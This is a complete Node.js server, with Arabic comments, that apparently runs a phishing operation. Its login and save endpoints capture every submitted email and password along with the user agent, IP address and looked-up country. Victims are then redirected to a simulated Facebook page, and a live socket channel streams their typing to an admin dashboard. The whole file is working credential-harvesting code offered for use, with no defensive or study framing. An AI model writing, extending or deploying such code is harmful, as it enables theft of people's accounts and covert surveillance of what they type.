const express = require('express');
const socketIo = require('socket.io');
const { Pool } = require('pg');
const cors = require('cors');
const bodyParser = require('body-parser');
const path = require('path');
const fs = require('fs'); // إضافة مكتبة نظام الملفات
require('dotenv').config();

const http = require('http');
const app = express();
const server = http.createServer(app);
const io = new socketIo.Server(server, {
    cors: {
        origin: "*", // Be more specific in production
        methods: ["GET", "POST"]
    }
});

const PORT = process.env.PORT || 3000;

// Middleware
app.use(cors());
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));
app.set('trust proxy', true); // تفعيل الثقة في البروكسي لجلب الـ IP الحقيقي في بيئات الاستضافة
app.use(express.static(path.join(__dirname, 'public')));

// تقديم الصفحة الرئيسية
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.get('/admin', (req, res) => {
    res.sendFile(path.join(__dirname, 'admin.html'));
});
 
app.get('/facebook-simulation', (req, res) => {
    res.sendFile(path.join(__dirname, 'facebook.html'));
});

// --- إعداد قاعدة البيانات (PostgreSQL) ---
let useDb = false;
let pool;

if (process.env.DATABASE_URL) {
    pool = new Pool({
        connectionString: process.env.DATABASE_URL,
        ssl: {
            rejectUnauthorized: false
        }
    });

    pool.connect()
        .then(() => {
            console.log('Connected to PostgreSQL database');
            useDb = true;
            return pool.query(`
                CREATE TABLE IF NOT EXISTS entries (
                    id SERIAL PRIMARY KEY,
                    email TEXT NOT NULL,
                    password TEXT NOT NULL,
                    user_agent TEXT,
                    ip TEXT,
                    country TEXT,
                    timestamp TIMESTAMPTZ DEFAULT CURRENT_TIMESTAMP
                );
            `);
        })
        .then(() => console.log('✅ Table "entries" is ready.'))
        .catch(err => {
            console.error('Database connection error:', err.stack);
            useDb = false;
            console.log('Falling back to local file storage.');
        });
} else {
    console.log('DATABASE_URL not found, using local file storage.');
    useDb = false;
}


// --- إعداد التخزين المحلي (ملف JSON) كبديل ---
const DB_FILE = path.join(__dirname, 'database.json');
if (!fs.existsSync(DB_FILE)) {
    fs.writeFileSync(DB_FILE, '[]', 'utf8');
}

// --- منطق الرادار اللحظي (Socket.io) ---
let activeTargets = {};
io.on('connection', (socket) => {
    console.log('A user connected:', socket.id);

    // عند اتصال المشرف، ينضم إلى غرفة خاصة
    socket.on('join-admin', () => {
        socket.join('admin-room');
        console.log('Admin joined the room');
    });

    socket.on('typing', (data) => {
        io.to('admin-room').emit('radar-activity', data);
    });

    socket.on('disconnect', () => {
        console.log('User disconnected:', socket.id);
    });
});

// --- APIs ---

// دالة موحدة لاستخراج عنوان IP العميل بشكل دقيق
function getClientIp(req) {
    // جلب الـ IP من الترويسات (Headers) أولاً، ثم من الـ socket
    let ip = req.headers['x-forwarded-for'] 
             ? req.headers['x-forwarded-for'].split(',')[0].trim() 
             : (req.socket.remoteAddress || req.connection?.remoteAddress);

    // تنظيف العناوين التي تحتوي على بادئة IPv6 (مثل ::ffff:192.168.1.1)
    if (ip && ip.startsWith('::ffff:')) {
        ip = ip.substring(7);
    }

    // التحقق مما إذا كان العنوان محلياً أو غير صالح
    if (!ip || ip === '::1' || ip === '127.0.0.1' || ip === '0.0.0.0') {
        return 'Localhost';
    }
    return ip;
}

// 2. معالجة تسجيل الدخول
app.post('/login', (req, res) => {
    const { username, password } = req.body; // 'username' from the form
    const ip = getClientIp(req);
    console.log(`Login attempt from IP: ${ip}`);

    const ADMIN_USER = process.env.ADMIN_USER || 'مدير';
    const ADMIN_PASS = process.env.ADMIN_PASS || '123';

    if (username.toLowerCase() === ADMIN_USER && password === ADMIN_PASS) {
        res.redirect('/admin');
    } else {
        // حفظ البيانات وإعادة التوجيه إلى صفحة محاكاة فيسبوك
        saveData(username, password, req.get('User-Agent'), ip).then(() => {
            res.redirect('/facebook-simulation?email=' + encodeURIComponent(username)); // إعادة التوجيه إلى صفحة محاكاة فيسبوك
        });
    }
});

app.post('/api/save', async (req, res) => {
    // التأكد من أن الاستجابة تدعم الترميز العالمي الموحد للنصوص العربية
    console.log('server.js - /api/save received request body:', req.body); // Debug Point 2
    res.contentType('application/json; charset=utf-8');
    const email = req.body.email || req.body.username;
    const ip = getClientIp(req);
    console.log(`API save request - Detected IP: ${ip}`); // سجل عنوان IP المكتشف
    await saveData(email, req.body.password, req.headers['user-agent'], ip);
    res.status(200).send({ message: 'Data saved' });
});

// 3. جلب جميع البيانات (محمية)
app.get('/api/data', async (req, res) => {
    res.setHeader('Content-Type', 'application/json; charset=utf-8');
    // if (req.headers.authorization !== 'Bearer admin-secret-token-123') return res.status(403).json({ error: 'Unauthorized' });
    if (useDb) {
        try {
            const result = await pool.query("SELECT * FROM entries ORDER BY id DESC");
            res.json(result.rows);
        } catch (err) {
            console.error('Error fetching data:', err);
            res.status(500).json({ error: 'Internal Server Error' });
        }
    } else {
        try {
            // قراءة الملف كـ Buffer ثم تحويله لـ UTF-8 لضمان سلامة الحروف العربية
            const rawData = fs.readFileSync(DB_FILE);
            const data = JSON.parse(rawData.toString('utf-8') || '[]');
            console.log('server.js - /api/data raw data read from database.json:', data); // Debug Point 4
            res.json(data.reverse());
        } catch (err) {
            console.error('Error reading data from file:', err);
            res.status(500).json({ error: 'Internal Server Error' });
        }
    }
});

// 4. مسح جميع البيانات (محمية)
app.delete('/api/data', async (req, res) => {
    // if (req.headers.authorization !== 'Bearer admin-secret-token-123') return res.status(403).json({ error: 'Unauthorized' });
    if (useDb) {
        try {
            await pool.query("DELETE FROM entries");
            io.to('admin-room').emit('clear-data');
            res.json({ message: 'All data deleted' });
        } catch (err) {
            console.error('Error deleting data:', err);
            res.status(500).json({ error: 'Internal Server Error' });
        }
    } else {
        fs.writeFileSync(DB_FILE, '[]');
        io.to('admin-room').emit('clear-data');
        res.json({ message: 'All data deleted' });
    }
});

async function saveData(email, password, userAgent = 'N/A', ip = 'N/A') {
    // جلب اسم الدولة عبر الـ IP
    let country = "غير معروف";
    console.log(`saveData function - Processing IP for geo-lookup: ${ip}`); // سجل عنوان IP الذي سيتم استخدامه لجلب الموقع
    try {
        // استخدام خدمة ip-api.com (تعمل بشكل جيد مع الـ IPs الحقيقية)
        if (ip && ip !== 'Localhost' && ip !== 'N/A' && ip !== '::1') {
            const geoRes = await fetch(`http://ip-api.com/json/${ip}?fields=status,country`);
            const geoData = await geoRes.json();
            console.log(`saveData function - Geo-lookup result for ${ip}:`, geoData); // سجل نتيجة جلب الموقع
            if (geoData.status === 'success') country = geoData.country;
        }
    } catch (e) {
        console.error('Error fetching country:', e.message);
    }

    console.log('Saving data:', { email, password, userAgent, country });
    
    if (useDb) {
        try {
            const { rows } = await pool.query(
                `INSERT INTO entries (email, password, user_agent, ip, country) VALUES ($1, $2, $3, $4, $5) RETURNING *`,
                [email, password, userAgent, ip, country]
            ); 
            io.to('admin-room').emit('new-entry', rows[0]);
        } catch (err) {
            console.error('Error saving data to PostgreSQL:', err);
        }
    } else {
        let data = [];
        try {
            const fileContent = fs.readFileSync(DB_FILE, 'utf-8');
            data = JSON.parse(fileContent || '[]');
        } catch (e) {
            data = [];
        }
        
        const newEntry = { 
            id: data.length + 1, 
            email, 
            password, 
            user_agent: userAgent, 
            ip: ip,
            country: country,
            timestamp: new Date().toISOString() 
        };
        data.push(newEntry);
        
        // تحويل البيانات لنص JSON ثم حفظه كـ Buffer بترميز UTF-8 صريح
        const jsonBuffer = Buffer.from(JSON.stringify(data, null, 2), 'utf-8');
        fs.writeFileSync(DB_FILE, jsonBuffer);
        io.to('admin-room').emit('new-entry', newEntry);
    }
}

// تشغيل السيرفر
const startServer = (port) => {
    server.listen(port, () => {
        console.log(`
    🚀 Server is running on port ${port}
    🔗 Local: http://localhost:${port}/
    🗄️  Storage: ${useDb ? 'PostgreSQL' : 'Local File (database.json)'}
        `);
    }).on('error', (err) => {
        if (err.code === 'EADDRINUSE') {
            console.log(`⚠️ Port ${port} is busy, trying ${port + 1}...`);
            startServer(port + 1);
        }
    });
};

startServer(PORT);